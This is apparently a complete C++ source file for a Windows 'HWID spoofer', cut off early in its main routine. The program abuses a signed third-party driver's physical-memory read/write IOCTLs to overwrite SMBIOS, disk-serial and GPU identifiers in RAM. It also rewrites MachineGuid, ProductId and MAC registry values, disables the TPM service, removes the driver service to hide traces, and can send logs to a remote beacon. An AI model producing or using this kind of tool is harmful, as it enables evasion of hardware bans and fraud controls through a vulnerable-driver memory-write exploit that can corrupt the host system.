// language: C++, file: myio_spoofer_final.cpp, target: Windows 11 x64 (mingw-w64 static)
// v4: RAM-map-driven page scan (registry ResourceMap / SMBIOS Type 19 fallback), timed page reads,
//     4 MB progress ticks, persistent beacon log, page-safe 4 KB phys read/write.
// Requires: MyIoX64.sys loaded (service MyIo64), running as admin, device \\.\MyIo
#include <windows.h>
#include <winioctl.h>
#include <winhttp.h>
#include <iphlpapi.h>
#include <cstdio>
#include <cstdarg>
#include <cstdint>
#include <vector>
#include <string>
#include <sstream>
#include <iomanip>
#include <random>
#include <chrono>
#include <algorithm>
#include <cstring>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ntdll.lib")
#pragma comment(lib, "winhttp.lib")

// ==================== progress log (stdout + persistent beacon POST) ====================
static std::string g_beaconUrl;
static HINTERNET g_bSession = nullptr, g_bConnect = nullptr;
static std::wstring g_bConnectedHost;
static INTERNET_PORT g_bConnectedPort = 0;
static CRITICAL_SECTION g_bLock;
static bool g_bLockInit = false;

static void BeaconPost(const char* body) {
    if (g_beaconUrl.empty()) return;
    if (!g_bLockInit) { InitializeCriticalSection(&g_bLock); g_bLockInit = true; }
    std::wstring wurl(g_beaconUrl.begin(), g_beaconUrl.end());
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256] = L""; wchar_t path[1024] = L"";
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 1023;
    if (!WinHttpCrackUrl(wurl.c_str(), (DWORD)wurl.size(), 0, &uc)) return;
    std::wstring req = path;
    if (uc.lpszExtraInfo && uc.dwExtraInfoLength) req.append(uc.lpszExtraInfo, uc.dwExtraInfoLength);
    if (req.empty()) req = L"/";
    EnterCriticalSection(&g_bLock);
    if (!g_bSession) {
        g_bSession = WinHttpOpen(L"spoofer/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (g_bSession) WinHttpSetTimeouts(g_bSession, 3000, 3000, 3000, 5000);
    }
    if (g_bSession && (!g_bConnect || g_bConnectedHost != host || g_bConnectedPort != uc.nPort)) {
        if (g_bConnect) { WinHttpCloseHandle(g_bConnect); g_bConnect = nullptr; }
        g_bConnect = WinHttpConnect(g_bSession, host, uc.nPort, 0);
        g_bConnectedHost = host; g_bConnectedPort = uc.nPort;
        if (!g_bConnect) { WinHttpCloseHandle(g_bSession); g_bSession = nullptr; }
    }
    bool sent = false;
    if (g_bSession && g_bConnect) {
        HINTERNET hR = WinHttpOpenRequest(g_bConnect, L"POST", req.c_str(), nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
        if (hR) {
            DWORD len = (DWORD)strlen(body);
            if (WinHttpSendRequest(hR, L"Content-Type: text/plain\r\n", (DWORD)-1L, (LPVOID)body, len, len, 0) && WinHttpReceiveResponse(hR, nullptr)) sent = true;
            WinHttpCloseHandle(hR);
        }
    }
    if (!sent) { if (g_bConnect) { WinHttpCloseHandle(g_bConnect); g_bConnect = nullptr; } }
    LeaveCriticalSection(&g_bLock);
}

static void spuf_log(const char* fmt, ...) {
    char buf[2048];
    va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fputs(buf, stdout); fflush(stdout);
    BeaconPost(buf);
}
#define printf spuf_log

// ==================== MyIoX64 primitive (real ABI, confirmed on Windows) ====================
// Device \\.\MyIo. 0x80102040 = phys read {u32 phys, u32 width(1/2/4), u32 count} -> out[width*count]
//                    0x80102044 = phys write {header, data[width*count]}
// Physical address is 32-bit. One 4 KB page per IOCTL: multi-page MmMapIoSpace hangs/crashes the box.
#define MYIO_DEVICE_NAME L"\\\\.\\MyIo"
#define IOCTL_MYIO_READ  0x80102040
#define IOCTL_MYIO_WRITE 0x80102044

#pragma pack(push, 1)
struct MyioPhysHdr { uint32_t phys; uint32_t width; uint32_t count; };
#pragma pack(pop)

class MyIo {
public:
    HANDLE hDev = INVALID_HANDLE_VALUE;
    bool Open() {
        hDev = CreateFileW(MYIO_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, 0, nullptr);
        return hDev != INVALID_HANDLE_VALUE;
    }
    void Close() { if (hDev != INVALID_HANDLE_VALUE) { CloseHandle(hDev); hDev = INVALID_HANDLE_VALUE; } }
    bool ReadPhys(ULONGLONG phys, void* out, ULONG size) {
        uint8_t* dst = (uint8_t*)out;
        while (size > 0) {
            if (phys >= 0x100000000ULL) return false;
            ULONG chunk = 0x1000 - (ULONG)(phys & 0xFFF);
            if (chunk > size) chunk = size;
            MyioPhysHdr hdr{ (uint32_t)phys, 1u, chunk };
            DWORD ret = 0;
            if (!DeviceIoControl(hDev, IOCTL_MYIO_READ, &hdr, sizeof(hdr), dst, chunk, &ret, nullptr)) return false;
            phys += chunk; dst += chunk; size -= chunk;
        }
        return true;
    }
    bool WritePhys(ULONGLONG phys, const void* in, ULONG size) {
        const uint8_t* src = (const uint8_t*)in;
        while (size > 0) {
            if (phys >= 0x100000000ULL) return false;
            ULONG chunk = 0x1000 - (ULONG)(phys & 0xFFF);
            if (chunk > size) chunk = size;
            std::vector<uint8_t> buf(12 + chunk);
            MyioPhysHdr hdr{ (uint32_t)phys, 1u, chunk };
            memcpy(buf.data(), &hdr, 12);
            memcpy(buf.data() + 12, src, chunk);
            DWORD ret = 0;
            if (!DeviceIoControl(hDev, IOCTL_MYIO_WRITE, buf.data(), (DWORD)buf.size(), nullptr, 0, &ret, nullptr)) return false;
            phys += chunk; src += chunk; size -= chunk;
        }
        return true;
    }
};

// ==================== timed single-page reader (abandon stuck page after timeout) ====================
struct ReaderCtx { MyIo* io; HANDLE req; HANDLE done; volatile LONG ok; ULONGLONG phys; uint8_t* out; ULONG size; };
static DWORD WINAPI ReaderThread(LPVOID p) {
    ReaderCtx* c = (ReaderCtx*)p;
    for (;;) {
        WaitForSingleObject(c->req, INFINITE);
        ResetEvent(c->req);
        bool o = c->io->ReadPhys(c->phys, c->out, c->size);
        InterlockedExchange(&c->ok, o ? 1 : 0);
        SetEvent(c->done);
    }
    return 0;
}
class TimedReader {
    MyIo* io_; ReaderCtx* cur_ = nullptr;
    void Spawn() {
        cur_ = new ReaderCtx{};
        cur_->io = io_;
        cur_->req = CreateEventW(nullptr, TRUE, FALSE, nullptr);
        cur_->done = CreateEventW(nullptr, TRUE, FALSE, nullptr);
        CreateThread(nullptr, 0, ReaderThread, cur_, 0, nullptr);
    }
public:
    explicit TimedReader(MyIo* io) : io_(io) { Spawn(); }
    // 1 = ok, 0 = io error, -1 = timeout (page abandoned, new worker spawned)
    int Read(ULONGLONG phys, uint8_t* out, ULONG size, DWORD timeoutMs) {
        InterlockedExchange(&cur_->ok, -1);
        cur_->phys = phys; cur_->out = out; cur_->size = size;
        ResetEvent(cur_->done);
        SetEvent(cur_->req);
        if (WaitForSingleObject(cur_->done, timeoutMs) == WAIT_OBJECT_0) return cur_->ok == 1 ? 1 : 0;
        cur_ = nullptr; // abandon stuck worker thread/context
        Spawn();
        return -1;
    }
};

// ==================== RNG ====================
static std::mt19937_64 g_rng(std::chrono::high_resolution_clock::now().time_since_epoch().count());
static void RandBytes(uint8_t* out, size_t n) { for (size_t i = 0; i < n; i++) out[i] = (uint8_t)(g_rng() & 0xFF); }
static std::string RandHex(size_t n) {
    static const char* H = "0123456789ABCDEF"; std::string s; s.reserve(n);
    for (size_t i = 0; i < n; i++) s += H[g_rng() & 0xF];
    return s;
}

// ==================== RAM map ====================
struct RamRange { uint64_t base; uint64_t len; };
static std::vector<RamRange> g_ram;
static uint64_t g_scanTimeouts = 0, g_scanErrors = 0;

static uint64_t RangesTotal(const std::vector<RamRange>& r) { uint64_t t = 0; for (auto& x : r) t += x.len; return t; }

// CM_PARTIAL_RESOURCE_DESCRIPTOR as emitted on the wire (verified from raw .Translated dump):
// 20 bytes: [0]=Type(3=Memory) [1]=ShareDisposition [2..3]=Flags [4..11]=Start(u64) [12..15]=Length(u32) [16..19]=pad
static bool ParsePhysResList(const std::vector<uint8_t>& buf, std::vector<RamRange>& out) {
    out.clear();
    if (buf.size() < 32) return false;
    const uint8_t* p = buf.data(); const uint8_t* end = p + buf.size();
    uint32_t count = *(const uint32_t*)p; p += 4;
    if (count == 0 || count > 64) return false;
    for (uint32_t i = 0; i < count && p + 16 <= end; i++) {
        p += 8; // InterfaceType + BusNumber
        if (p + 8 > end) break;
        uint32_t n = *(const uint32_t*)(p + 4); p += 8;
        if (n > 100000) return false;
        for (uint32_t j = 0; j < n; j++) {
            if (p + 20 > end) return false;
            const uint8_t* d = p;
            p += 20;
            if (d[0] == 3) { // CmResourceTypeMemory
                uint64_t s = *(const uint64_t*)(d + 4);
                uint32_t l = *(const uint32_t*)(d + 12);
                if (l > 0) out.push_back({ s, l });
            }
        }
    }
    return !out.empty();
}

static bool GetRamMapRegistry(std::vector<RamRange>& out) {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory", 0, KEY_READ, &hk) != ERROR_SUCCESS) {
        printf("[!] registry key RESOURCEMAP\\System Resources\\Physical Memory not found\n");
        return false;
    }
    DWORD sz = 0, type = 0;
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, nullptr, &sz) != ERROR_SUCCESS || sz < 32) { RegCloseKey(hk); printf("[!] .Translated value missing (sz=%lu)\n", sz); return false; }
    std::vector<uint8_t> buf(sz);
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, buf.data(), &sz) != ERROR_SUCCESS) { RegCloseKey(hk); return false; }
    RegCloseKey(hk);
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms); GlobalMemoryStatusEx(&ms);
    std::vector<RamRange> a;
    bool okA = ParsePhysResList(buf, a);
    printf("[*] ResourceMap bytes=%lu os_total_phys=%.2f GB parsed=%s ranges=%u total=%llu MB\n",
           sz, (double)ms.ullTotalPhys / 1073741824.0, okA ? "ok" : "no", (unsigned)a.size(), (unsigned long long)(RangesTotal(a) >> 20));
    if (okA && RangesTotal(a) >= (64ULL << 20)) { out = a; return true; }
    char hex[512] = ""; int pos = 0;
    for (size_t i = 0; i < buf.size() && i < 96 && pos < 480; i++) pos += snprintf(hex + pos, sizeof(hex) - pos, "%02x ", buf[i]);
    printf("[!] ResourceMap parse failed; raw[%lu]: %s\n", sz, hex);
    return false;
}

static bool GetRamMapSmbios19(const std::vector<uint8_t>& table, std::vector<RamRange>& out) {
    out.clear();
    if (table.size() < 16) return false;
    size_t off = 0;
    while (off + 4 <= table.size()) {
        uint8_t type = table[off], len = table[off + 1];
        if (len < 4) break;
        size_t next = off + len;
        while (next + 1 < table.size() && !(table[next] == 0 && table[next + 1] == 0)) next++;
        next += 2;
        if (type == 19 && len >= 0x0F) {
            uint64_t sKB = *(const uint32_t*)(table.data() + off + 4);
            uint64_t eKB = *(const uint32_t*)(table.data() + off + 8);
            if (sKB == 0xFFFFFFFFULL && len >= 0x1F) {
                sKB = *(const uint64_t*)(table.data() + off + 0x0F);
                eKB = *(const uint64_t*)(table.data() + off + 0x17);
            }
            if (eKB >= sKB && eKB > 0) out.push_back({ sKB * 1024ULL, (eKB - sKB + 1) * 1024ULL });
        }
        if (type == 127) break;
        off = next;
    }
    return !out.empty();
}

static void PrintRamMap(const char* source) {
    std::sort(g_ram.begin(), g_ram.end(), [](const RamRange& a, const RamRange& b) { return a.base < b.base; });
    uint64_t total = RangesTotal(g_ram);
    uint64_t lowest = g_ram.empty() ? 0 : g_ram.front().base;
    uint64_t highest = g_ram.empty() ? 0 : g_ram.back().base + g_ram.back().len;
    printf("[*] RAM map source=%s: %u ranges, total %.2f GB, low 0x%llX-0x%llX, high end 0x%llX\n",
           source, (unsigned)g_ram.size(), (double)total / 1073741824.0, lowest,
           g_ram.empty() ? 0 : (unsigned long long)g_ram.front().base + g_ram.front().len, highest);
    for (size_t i = 0; i < g_ram.size() && i < 16; i++)
        printf("    range[%u]: 0x%llX-0x%llX (%.1f MB)\n", (unsigned)i, (unsigned long long)g_ram[i].base, (unsigned long long)(g_ram[i].base + g_ram[i].len), (double)g_ram[i].len / 1048576.0);
    if (g_ram.size() > 16) printf("    ... %u more ranges\n", (unsigned)(g_ram.size() - 16));
}

// ==================== 1. SMBIOS ====================
struct SmbiosLoc { ULONGLONG TablePhys = 0; ULONG TableSize = 0; bool Found = false; };

static bool PatchSmbiosBuffer(std::vector<uint8_t>& table) {
    auto patchStringAt = [&](ULONG strTableOff, uint8_t idx, const std::string& repl) {
        if (idx == 0) return;
        ULONG s = strTableOff;
        for (uint8_t i = 1; i < idx; i++) { while (s < table.size() && table[s] != 0) s++; s++; }
        ULONG end = s; while (end < table.size() && table[end] != 0) end++;
        ULONG maxLen = end - s;
        for (ULONG i = 0; i < maxLen; i++) {
            if (s + i >= table.size()) break;
            table[s + i] = (i < repl.size()) ? repl[i] : 0x20;
        }
    };
    ULONG off = 0; bool changed = false;
    while (off + 4 <= table.size()) {
        uint8_t type = table[off], len = table[off + 1];
        if (len < 4 || off + len > table.size()) break;
        ULONG strOff = off + len;
        while (strOff + 1 < table.size() && !(table[strOff] == 0 && table[strOff+1] == 0)) strOff++;
        strOff += 2; if (strOff > table.size()) strOff = table.size();
        if (type == 1) {
            uint8_t u[16]; RandBytes(u, 16);
            memcpy(&table[off + 0x08], u, 16); // UUID
            patchStringAt(off + len, table[off + 0x19], RandHex(16)); // serial
            patchStringAt(off + len, table[off + 0x18], "SPOOF-SKU-" + RandHex(6)); // SKU
            changed = true;
        } else if (type == 2) {
            patchStringAt(off + len, table[off + 0x07], RandHex(16)); // baseboard serial
            changed = true;
        } else if (type == 4) {
            patchStringAt(off + len, table[off + 0x20], RandHex(16)); // CPU serial
            changed = true;
        }
        off = strOff;
    }
    return changed;
}

// Legacy BIOS anchor (_SM_/_SM3_ in 0xF0000-0xFFFFF). On UEFI this is absent.
static bool FindSmbiosLegacy(MyIo& io, SmbiosLoc& loc) {
    for (ULONGLONG base = 0xF0000; base < 0x100000; base += 0x1000) {
        uint8_t buf[0x1000];
        if (!io.ReadPhys(base, buf, sizeof(buf))) continue;
        for (ULONG off = 0; off + 4 < sizeof(buf); off += 16) {
            if ((buf[off]=='_'&&buf[off+1]=='S'&&buf[off+2]=='M'&&buf[off+3]=='_') ||
                (buf[off]=='_'&&buf[off+1]=='S'&&buf[off+2]=='M'&&buf[off+3]=='3')) {
                uint64_t tablePhys = 0; uint16_t tableLen = 0;
                memcpy(&tablePhys, buf + off + 0x18, 8);
                memcpy(&tableLen,  buf + off + 0x16, 2);
                if (tablePhys < 0x100000000ULL && tableLen > 0 && tableLen < 0x10000) {
                    loc.TablePhys = tablePhys; loc.TableSize = tableLen; loc.Found = true;
                    return true;
                }
            }
        }
    }
    return false;
}

// UEFI path: raw SMBIOS table from GetSystemFirmwareTable('RSMB'); locate its physical copies by scanning
// RAM-map ranges page by page (timed, skipping stuck pages), verify full table, patch Type 1/2/4.
static ULONG FindAndPatchSmbiosUefi(MyIo& io, const std::vector<uint8_t>& table, ULONGLONG minPhys, ULONGLONG maxPhys) {
    if (table.size() < 24) return 0;
    size_t nlen = (std::min<size_t>)(48, table.size());
    std::vector<uint8_t> needle(table.begin(), table.begin() + nlen);
    const ULONG CHUNK = 0x1000;
    ULONG copies = 0;
    TimedReader rd(&io);
    std::vector<uint8_t> page(CHUNK), window;
    uint64_t pages = 0, t0 = GetTickCount64();
    for (auto& r : g_ram) {
        uint64_t lo = (r.base > minPhys) ? r.base : minPhys;
        uint64_t hi = ((r.base + r.len) < maxPhys) ? (r.base + r.len) : maxPhys;
        lo = (lo + 0xFFFULL) & ~0xFFFULL;
        hi &= ~0xFFFULL;
        if (lo >= hi) continue;
        printf("[*] smbios locate range 0x%llX-0x%llX\n", (unsigned long long)lo, (unsigned long long)hi);
        size_t tailLen = 0; window.clear();
        for (uint64_t base = lo; base < hi; base += CHUNK) {
            if ((pages++ & 0x3FFULL) == 0) printf("[*] smbios scan progress: 0x%llX\n", (unsigned long long)base);
            ULONG sz = (ULONG)(((hi - base) < CHUNK) ? (hi - base) : CHUNK);
            int rr = rd.Read(base, page.data(), sz, 2000);
            if (rr < 0) { g_scanTimeouts++; printf("[!] page 0x%llX read timeout — skipping\n", (unsigned long long)base); tailLen = 0; window.clear(); continue; }
            if (rr == 0) { g_scanErrors++; if (g_scanErrors <= 16) printf("[!] page 0x%llX read failed — skipping\n", (unsigned long long)base); tailLen = 0; window.clear(); continue; }
            window.resize(tailLen + sz);
            memcpy(window.data() + tailLen, page.data(), sz);
            ULONGLONG winBase = base - tailLen;
            auto it = std::search(window.begin(), window.end(), needle.begin(), needle.end());
            while (it != window.end()) {
                ULONGLONG cand = winBase + (ULONGLONG)(it - window.begin());
                std::vector<uint8_t> full(table.size());
                bool vok = false;
                if (cand + full.size() <= 0x100000000ULL)
                    vok = io.ReadPhys(cand, full.data(), (ULONG)full.size()) && memcmp(full.data(), table.data(), table.size()) == 0;
                if (vok) {
                    std::vector<uint8_t> patched = full;
                    if (PatchSmbiosBuffer(patched) && io.WritePhys(cand, patched.data(), (ULONG)patched.size())) {
                        copies++;
                        printf("[+] SMBIOS copy patched at phys 0x%llX (len=%u)\n", (unsigned long long)cand, (unsigned)patched.size());
                    }
                    it = std::search(it + (long)full.size(), window.end(), needle.begin(), needle.end());
                } else {
                    it = std::search(it + 1, window.end(), needle.begin(), needle.end());
                }
            }
            size_t keep = (needle.size() - 1 < window.size()) ? (needle.size() - 1) : window.size();
            std::vector<uint8_t> nextTail(window.end() - keep, window.end());
            window.assign(nextTail.begin(), nextTail.end());
            tailLen = keep;
        }
    }
    printf("[*] smbios locate done: copies=%u pages=%llu timeouts=%llu errors=%llu elapsed=%llums\n",
           copies, (unsigned long long)pages, (unsigned long long)g_scanTimeouts, (unsigned long long)g_scanErrors, (unsigned long long)(GetTickCount64() - t0));
    return copies;
}

// ==================== generic RAM-map string scan/patch ====================
static ULONG ScanAndPatchPhysical(MyIo& io, const std::string& needle,
                                  const std::string& repl, ULONGLONG minPhys,
                                  ULONGLONG maxPhys, bool padWithSpace) {
    ULONG patched = 0;
    if (needle.empty() || needle.size() > 0x1000) return 0;
    const ULONG CHUNK = 0x1000;
    TimedReader rd(&io);
    std::vector<uint8_t> page(CHUNK), window;
    size_t tailLen = 0;
    uint64_t pages = 0, t0 = GetTickCount64();
    for (auto& r : g_ram) {
        uint64_t lo = (r.base > minPhys) ? r.base : minPhys;
        uint64_t hi = ((r.base + r.len) < maxPhys) ? (r.base + r.len) : maxPhys;
        lo = (lo + 0xFFFULL) & ~0xFFFULL;
        hi &= ~0xFFFULL;
        if (lo >= hi) continue;
        printf("[*] scan range 0x%llX-0x%llX\n", (unsigned long long)lo, (unsigned long long)hi);
        tailLen = 0; window.clear();
        for (uint64_t base = lo; base < hi; base += CHUNK) {
            if ((pages++ & 0x3FFULL) == 0) printf("[*] scan progress: 0x%llX\n", (unsigned long long)base);
            ULONG sz = (ULONG)(((hi - base) < CHUNK) ? (hi - base) : CHUNK);
            int rr = rd.Read(base, page.data(), sz, 2000);
            if (rr < 0) { g_scanTimeouts++; printf("[!] page 0x%llX read timeout — skipping\n", (unsigned long long)base); tailLen = 0; window.clear(); continue; }
            if (rr == 0) { g_scanErrors++; if (g_scanErrors <= 16) printf("[!] page 0x%llX read failed — skipping\n", (unsigned long long)base); tailLen = 0; window.clear(); continue; }
            window.resize(tailLen + sz);
            memcpy(window.data() + tailLen, page.data(), sz);
            ULONGLONG winBase = base - tailLen;
            auto it = std::search(window.begin(), window.end(), needle.begin(), needle.end());
            while (it != window.end()) {
                ULONGLONG phys = winBase + (ULONGLONG)(it - window.begin());
                std::string rp = repl;
                if (rp.size() < needle.size() && padWithSpace) rp.resize(needle.size(), ' ');
                else if (rp.size() > needle.size()) rp.resize(needle.size());
                if (rp == needle) patched++;
                else if (io.WritePhys(phys, rp.data(), (ULONG)rp.size())) patched++;
                it = std::search(it + 1, window.end(), needle.begin(), needle.end());
            }
            size_t keep = (needle.size() - 1 < window.size()) ? (needle.size() - 1) : window.size();
            std::vector<uint8_t> nextTail(window.end() - keep, window.end());
            window.assign(nextTail.begin(), nextTail.end());
            tailLen = keep;
        }
    }
    printf("[*] scan done: patched=%u pages=%llu timeouts=%llu errors=%llu elapsed=%llums\n",
           patched, (unsigned long long)pages, (unsigned long long)g_scanTimeouts, (unsigned long long)g_scanErrors, (unsigned long long)(GetTickCount64() - t0));
    return patched;
}

// 1 GB first; expand to the second GB only if nothing was found (expansion is always printed)
static ULONG ScanAndPatchPhysical1G(MyIo& io, const std::string& needle, const std::string& repl, bool padWithSpace) {
    ULONG n = ScanAndPatchPhysical(io, needle, repl, 0x100000, 0x40000000ULL, padWithSpace);
    if (n == 0) {
        printf("[*] 0 hits in 0x100000-0x40000000 - expanding scan to 0x40000000-0x80000000\n");
        n = ScanAndPatchPhysical(io, needle, repl, 0x40000000ULL, 0x80000000ULL, padWithSpace);
        if (n == 0) printf("[*] 0 hits in 0x40000000-0x80000000 (1 GB + 1 GB done)\n");
    }
    return n;
}

// ==================== 2. Disk serial ====================
static void PatchDiskSerial(MyIo& io) {
    for (int i = 0; i < 4; i++) {
        wchar_t path[64]; swprintf_s(path, L"\\\\.\\PhysicalDrive%d", i);
        HANDLE h = CreateFileW(path, 0, FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING, 0, nullptr);
        if (h == INVALID_HANDLE_VALUE) continue;
        STORAGE_PROPERTY_QUERY q{}; q.PropertyId = StorageDeviceProperty; q.QueryType = PropertyStandardQuery;
        BYTE buf[1024] = {}; DWORD ret = 0;
        BOOL ok = DeviceIoControl(h, IOCTL_STORAGE_QUERY_PROPERTY, &q, sizeof(q), buf, sizeof(buf), &ret, nullptr);
        CloseHandle(h);
        if (!ok || ret < sizeof(STORAGE_DEVICE_DESCRIPTOR)) continue;
        auto* d = (STORAGE_DEVICE_DESCRIPTOR*)buf;
        if (d->SerialNumberOffset == 0 || d->SerialNumberOffset >= ret) continue;
        std::string serial((char*)buf + d->SerialNumberOffset);
        if (serial.empty()) continue;
        printf("[*] Disk%d current serial: %s\n", i, serial.c_str());
        std::string spoof = RandHex(serial.size());
        ULONG n = ScanAndPatchPhysical1G(io, serial, spoof, true);
        printf("[+] Disk%d serial patched at %u physical locations\n", i, n);
    }
}

// ==================== 3. GPU UUID ====================
static std::string GetCurrentGpuUuid() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000",
        0, KEY_READ, &hk) == ERROR_SUCCESS) {
        wchar_t val[128]; DWORD sz = sizeof(val);
        if (RegQueryValueExW(hk, L"AdapterUUID", nullptr, nullptr, (LPBYTE)val, &sz) == ERROR_SUCCESS) {
            RegCloseKey(hk);
            std::wstring ws(val); return std::string(ws.begin(), ws.end());
        }
        RegCloseKey(hk);
    }
    return "";
}

static void PatchGpuUuid(MyIo& io) {
    std::string cur = GetCurrentGpuUuid();
    if (cur.empty()) {
        printf("[*] GPU UUID: registry AdapterUUID empty — no GPU UUID string to patch (expected no-op on this VM)\n");
        return;
    }
    printf("[*] GPU UUID current: %s\n", cur.c_str());
    std::string spoof = RandHex(cur.size());
    ULONG n = ScanAndPatchPhysical1G(io, cur, spoof, true);
    printf("[+] GPU UUID patched at %u physical locations\n", n);
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e968-e325-11ce-bfc1-08002be10318}\\0000",
        0, KEY_WRITE, &hk) == ERROR_SUCCESS) {
        std::wstring ws(spoof.begin(), spoof.end());
        RegSetValueExW(hk, L"AdapterUUID", 0, REG_SZ, (LPBYTE)ws.c_str(), (DWORD)((ws.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hk);
    }
}

// ==================== 4. Registry mirrors ====================
static void PatchRegistryMirrors() {
    HKEY hk;
    auto setStr = [&](const wchar_t* path, const wchar_t* name, const std::wstring& v) {
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_WRITE, &hk) == ERROR_SUCCESS) {
            RegSetValueExW(hk, name, 0, REG_SZ, (LPBYTE)v.c_str(), (DWORD)((v.size() + 1) * sizeof(wchar_t)));
            RegCloseKey(hk);
        }
    };
    setStr(L"SOFTWARE\\Microsoft\\Cryptography", L"MachineGuid", L"00000000-0000-0000-0000-000000000001");
    setStr(L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", L"ProductId", L"00000-00000-00000-AAAAA");
    setStr(L"SYSTEM\\CurrentControlSet\\Control\\IDConfigDB\\Hardware Profiles\\0001",
           L"HwProfileGuid", L"{00000000-0000-0000-0000-000000000001}");
    setStr(L"SOFTWARE\\Microsoft\\SQMClient", L"MachineId", L"{00000000-0000-0000-0000-000000000001}");
}

// ==================== 5. MAC ====================
// v4.2 filter: match every real/virtual NIC (Hyper-V Network Adapter, Mellanox ConnectX, Hyper-V Virtual
// Ethernet, Intel/Realtek/Broadcom/...), skip pseudo devices. Old filter only matched Ethernet/Wi-Fi/Wireless.
static bool IsRealNicDesc(const std::wstring& d) {
    static const wchar_t* skip[] = { L"Kernel Debug", L"Virtual Switch Extension", L"WAN Miniport", L"LightWeight",
        L"Teredo", L"Tunneling", L"Loopback", L"IP-Tunnel", L"PPTP", L"L2TP", L"SSTP", L"IKEv2", L"PPP", L"6LoWPAN", nullptr };
    for (int i = 0; skip[i]; i++) if (d.find(skip[i]) != std::wstring::npos) return false;
    static const wchar_t* keep[] = { L"Ethernet", L"Wi-Fi", L"Wireless", L"802.11", L"Mellanox", L"ConnectX", L"Hyper-V Network",
        L"Hyper-V Virtual Ethernet", L"Azure Network Adapter", L"NetVSC", L"Realtek", L"Intel", L"Broadcom", L"Atheros", L"Marvell", L"Qualcomm",
        L"NVIDIA", L"Killer", L"Rivet", L"Virtio", L"Xen", L"VMware", L"VirtualBox", L"DEC", L"TAP", nullptr };
    for (int i = 0; keep[i]; i++) if (d.find(keep[i]) != std::wstring::npos) return true;
    return false;
}
static void PatchMacAddress() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Class\\{4d36e972-e325-11ce-bfc1-08002be10318}",
        0, KEY_READ | KEY_WRITE, &hk) != ERROR_SUCCESS) return;
    wchar_t sub[256]; DWORD idx = 0;
    while (RegEnumKeyW(hk, idx++, sub, 256) == ERROR_SUCCESS) {
        HKEY s;
        if (RegOpenKeyExW(hk, sub, 0, KEY_READ | KEY_WRITE, &s) == ERROR_SUCCESS) {
            wchar_t desc[256]; DWORD sz = sizeof(desc);
            if (RegQueryValueExW(s, L"DriverDesc", nullptr, nullptr, (LPBYTE)desc, &sz) == ERROR_SUCCESS) {
                std::wstring d(desc);
                if (IsRealNicDesc(d)) {
                    std::string mac = RandHex(12);
                    std::wstring w(mac.begin(), mac.end());
                    RegSetValueExW(s, L"NetworkAddress", 0, REG_SZ, (LPBYTE)w.c_str(), (DWORD)((w.size() + 1) * sizeof(wchar_t)));
                    printf("[*] MAC NetworkAddress set on adapter %ls -> %s\n", desc, mac.c_str());
                }
            }
            RegCloseKey(s);
        }
    }
    RegCloseKey(hk);
}

// ==================== 6. EFI runtime variable name scan (count only) ====================
static void PatchEfiRuntime(MyIo& io) {
    std::wstring needle = L"BootOrder";
    std::vector<uint8_t> n(needle.size() * 2);
    memcpy(n.data(), needle.data(), n.size());
    std::string s((char*)n.data(), n.size());
    ULONG n1 = ScanAndPatchPhysical(io, s, s, 0x100000, 0x40000000ULL, false);
    printf("[*] EFI runtime scan: %u BootOrder name references found in first 1 GB (name count only, data not patched)\n", n1);
}

// ==================== 7. TPM query mask ====================
static void MaskTpmPresence() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\TPM", 0, KEY_WRITE, &hk) == ERROR_SUCCESS) {
        DWORD zero = 0;
        RegSetValueExW(hk, L"Start", 0, REG_DWORD, (LPBYTE)&zero, sizeof(zero));
        RegCloseKey(hk);
        printf("[+] TPM registry Start=0 set (user-mode presence masked; EK attestation not attempted)\n");
    } else {
        printf("[!] TPM service registry key not writable/absent\n");
    }
}

// ==================== 8. Cleanup ====================
static void CleanupDriver() {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceW(scm, L"MyIo64", SERVICE_ALL_ACCESS);
    if (svc) {
        SERVICE_STATUS st{};
        ControlService(svc, SERVICE_CONTROL_STOP, &st);
        DeleteService(svc);
        CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
}

// ==================== main ====================
int wmain(int argc, wchar_t** argv) {
    for (int i = 1; i < argc; i++) {
        std::wstring a = argv[i];
        if (a.rfind(L"--beacon=", 0) == 0) { std::wstring w = a.substr(9); g_beaconUrl.assign(w.begin(), w.end()); }
    }
    printf("[*] HWID Spoofer v4 — RAM-map-driven scan, timed page reads, 4 KB page IOCTLs\n");
    printf("[*] SMBIOS + disk serial + GPU UUID + MAC + registry + EFI + TPM mask\n\n");

    MyIo io;
    if (!io.Open()) { printf("[!] Cannot open \\\\.\\MyIo. Load MyIoX64.sys first.\n"); return 1; }
    printf("[+] \\\\.\\MyIo opened\n");

    // 0. phys read/write self-test on the already-proven page 0x100000
    {
